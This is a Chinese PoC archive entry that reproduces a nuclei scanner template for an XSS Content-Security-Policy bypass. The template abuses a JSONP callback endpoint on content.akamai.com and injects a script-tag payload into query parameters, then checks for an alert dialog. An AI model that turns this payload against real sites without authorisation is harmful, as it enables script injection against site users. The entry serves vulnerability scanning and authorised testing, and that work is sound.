---
title: 'akamai-content-csp-bypass: Content-Security-Policy Bypass - Akamai Content'
cve: ''
severity: 中危
type: ''
vendor: ''
product: akamai-content
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/akamai-content-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/JNYePF0-U_JyFup5dZ-eclVk2aTzrNxJU6uOeEY23qycmrdcPLp2Z_aK7DeCwd7PyY0quYQr5JhsXY__hp4drkM7eCvRN0iWxZZd_jiGYcQ
references:
- https://techdocs.akamai.com/edgeworkers/docs/content-security-policy
- https://techdocs.akamai.com/mpulse-boomerang/docs/content-security-policy-csp
- https://www.praetorian.com/blog/using-crlf-injection-to-bypass-akamai-web-app-firewall/
- https://www.akamai.com/blog/security/security-response-headers
- https://www.edgecompute.live/examples/content-security-policy/
- https://scrapfly.io/blog/posts/how-to-bypass-akamai-anti-scraping
- https://kariiem.medium.com/bypassing-an-akamai-waf-to-achieve-self-xss-via-csrf-chain-0fd28fcb9250
- https://infosecwriteups.com/akamai-bypass-advanced-xss-68634f082859
- https://github.com/Pushkarup/Akamai-WAF-Bypass-Payload
- https://www.giac.org/paper/gwapt/8252/content-security-policy-bypass-exploiting-misconfigurations/171869
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://www.verylazytech.com/pentesting-web/content-security-policy-csp-bypass
- https://payatu.com/blog/content-security-policy/
- https://cspbypass.com/
---

# akamai-content-csp-bypass: Content-Security-Policy Bypass - Akamai Content

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JNYePF0-U_JyFup5dZ-eclVk2aTzrNxJU6uOeEY23qycmrdcPLp2Z_aK7DeCwd7PyY0quYQr5JhsXY__hp4drkM7eCvRN0iWxZZd_jiGYcQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：akamai-content
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: akamai-content-csp-bypass

info:
  name: Content-Security-Policy Bypass - Akamai Content
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,akamai-content,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "akamai.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: akamai_content_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://content.akamai.com/index.php/form/getForm?munchkinId=113-DTN-266&form=1402&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "akamai_content_csp_xss == true"
# digest: 490a0046304402204eaef65480fae7b349d94f84b2f0f4048e2254364c98c6dc8c3eaa17664a06000220154fec4dc623c823e73f2915b076b477da8382cea237514d7d5070ed035a589f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_akamai-content-csp-bypass-content-security-policy-bypass-akamai-content.yaml`](../../pocs/2025/2025_akamai-content-csp-bypass-content-security-policy-bypass-akamai-content.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/akamai-content-csp-bypass.yaml
- https://techdocs.akamai.com/edgeworkers/docs/content-security-policy
- https://techdocs.akamai.com/mpulse-boomerang/docs/content-security-policy-csp
- https://www.praetorian.com/blog/using-crlf-injection-to-bypass-akamai-web-app-firewall/
- https://www.akamai.com/blog/security/security-response-headers
- https://www.edgecompute.live/examples/content-security-policy/
- https://scrapfly.io/blog/posts/how-to-bypass-akamai-anti-scraping
- https://kariiem.medium.com/bypassing-an-akamai-waf-to-achieve-self-xss-via-csrf-chain-0fd28fcb9250
- https://infosecwriteups.com/akamai-bypass-advanced-xss-68634f082859
- https://github.com/Pushkarup/Akamai-WAF-Bypass-Payload
- https://www.giac.org/paper/gwapt/8252/content-security-policy-bypass-exploiting-misconfigurations/171869
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://www.verylazytech.com/pentesting-web/content-security-policy-csp-bypass
- https://payatu.com/blog/content-security-policy/
- https://cspbypass.com/
